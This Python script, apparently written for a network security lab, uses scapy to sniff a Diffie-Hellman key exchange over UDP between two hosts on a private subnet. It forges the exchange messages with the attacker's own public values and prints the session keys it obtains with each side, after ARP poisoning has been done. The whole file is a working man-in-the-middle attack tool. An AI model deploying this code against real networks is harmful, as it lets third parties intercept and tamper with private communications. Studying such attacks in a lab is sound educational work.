#!/usr/bin/env python3
import argparse
import random
from dataclasses import dataclass

from utils import build_init_message, build_reply_message, parse_init_message, parse_reply_message

from scapy.arch import get_if_hwaddr
from scapy.layers.inet import IP, UDP
from scapy.layers.l2 import Ether, getmacbyip
from scapy.packet import Raw
from scapy.sendrecv import sendp, sniff

IP_A = "192.168.60.2"  # HostA 的 IP 地址
IP_B = "192.168.60.1"  # Server2 的 IP 地址
DEFAULT_PORT = 50000


@dataclass
# 定义数据类
class MitmState:
    p: int | None = None
    g: int | None = None
    ya: int | None = None
    yb: int | None = None
    s: int | None = None
    t: int | None = None
    ys: int | None = None
    yt: int | None = None


def ensure_attacker_keys(state: MitmState):
    if state.p is None or state.g is None:
        raise ValueError("missing p/g")
    if state.s is None:
        state.s = random.randint(2, state.p - 2)
        state.ys = pow(state.g, state.s, state.p)
    if state.t is None:
        state.t = random.randint(2, state.p - 2)
        state.yt = pow(state.g, state.t, state.p)


def print_keys(state: MitmState):
    if None in (state.p, state.ya, state.yb, state.s, state.t):
        return

    key_with_hosta = pow(state.ya, state.s, state.p)
    key_with_server = pow(state.yb, state.t, state.p)

    print("\n[+] HostM session keys")
    print(f"    captured HostA Ya = {state.ya}")
    print(f"    fake Ys sent to HostA = {state.ys}")
    print(f"    key_with_HostA = {key_with_hosta}")
    print(f"    captured Server Yb = {state.yb}")
    print(f"    fake Yt sent to Server = {state.yt}")
    print(f"    key_with_Server = {key_with_server}\n")


def main():
    parser = argparse.ArgumentParser(description="DH UDP MITM attacker for the lab")
    parser.add_argument("--iface", default="eth0")
    parser.add_argument("--hosta-ip", default=IP_A)
    parser.add_argument("--server-ip", default=IP_B)
    parser.add_argument("--port", type=int, default=DEFAULT_PORT)
    args = parser.parse_args()

    state = MitmState()

    # 获取A、B的Mac地址
    mac_m = get_if_hwaddr(args.iface)
    mac_a = getmacbyip(args.hosta_ip)
    mac_b = getmacbyip(args.server_ip)
    if not mac_a or not mac_b:
        raise RuntimeError("cannot resolve HostA or Server MAC; run ARP poisoning first and check connectivity")

    print("[*] DH MITM started")
    print(f"    iface = {args.iface}")
    print(f"    HostA = {args.hosta_ip} / {mac_a}")
    print(f"    Server = {args.server_ip} / {mac_b}")
    print(f"    HostM MAC = {mac_m}")
    print(f"    UDP port = {args.port}")

    def forward_modified(pkt):
        if Ether in pkt and pkt[Ether].src == mac_m:
            return
        if IP not in pkt or UDP not in pkt or Raw not in pkt:
            return
        if pkt[UDP].sport != args.port and pkt[UDP].dport != args.port:
            return

        try:
            payload = bytes(pkt[Raw].load).decode("utf-8")
        except UnicodeDecodeError:
            return

        # 解析HostA发往Server的DH_INIT消息，构造伪造的DH_INIT消息发给Server
        if pkt[IP].src == args.hosta_ip and pkt[IP].dst == args.server_ip:
            try:
                client_id, p, g, ya = parse_init_message(payload)
            except ValueError:
                return

            state.p = p
            state.g = g
            state.ya = ya
            ensure_attacker_keys(state) # 完善攻击者的信息
            forged_payload = build_init_message(client_id, p, g, state.yt).encode("utf-8")
            forged = (
                    Ether(src=mac_m, dst=mac_b)
                    / IP(src=args.hosta_ip, dst=args.server_ip)
                    / UDP(sport=pkt[UDP].sport, dport=pkt[UDP].dport)
                    / Raw(forged_payload)
            )

            print(f"\n[>] HostA -> Server captured: {payload}")
            print(f"[>] HostM -> Server forged: {forged_payload.decode()}")
            sendp(forged, iface=args.iface, verbose=False)
            return

        if pkt[IP].src == args.server_ip and pkt[IP].dst == args.hosta_ip:
            try:
                server_id, yb = parse_reply_message(payload)
            except ValueError:
                return

            state.yb = yb
            ensure_attacker_keys(state)
            forged_payload = build_reply_message(server_id, state.ys).encode("utf-8")
            forged = (
                    Ether(src=mac_m, dst=mac_a)
                    / IP(src=args.server_ip, dst=args.hosta_ip)
                    / UDP(sport=pkt[UDP].sport, dport=pkt[UDP].dport)
                    / Raw(forged_payload)
            )

            print(f"\n[<] Server -> HostA captured: {payload}")
            print(f"[<] HostM -> HostA forged: {forged_payload.decode()}")
            sendp(forged, iface=args.iface, verbose=False)
            print_keys(state)

    sniff_filter = f"udp port {args.port} and host {args.hosta_ip} and host {args.server_ip}"
    sniff(iface=args.iface, filter=sniff_filter, prn=forward_modified, store=False)


if __name__ == "__main__":
    main()
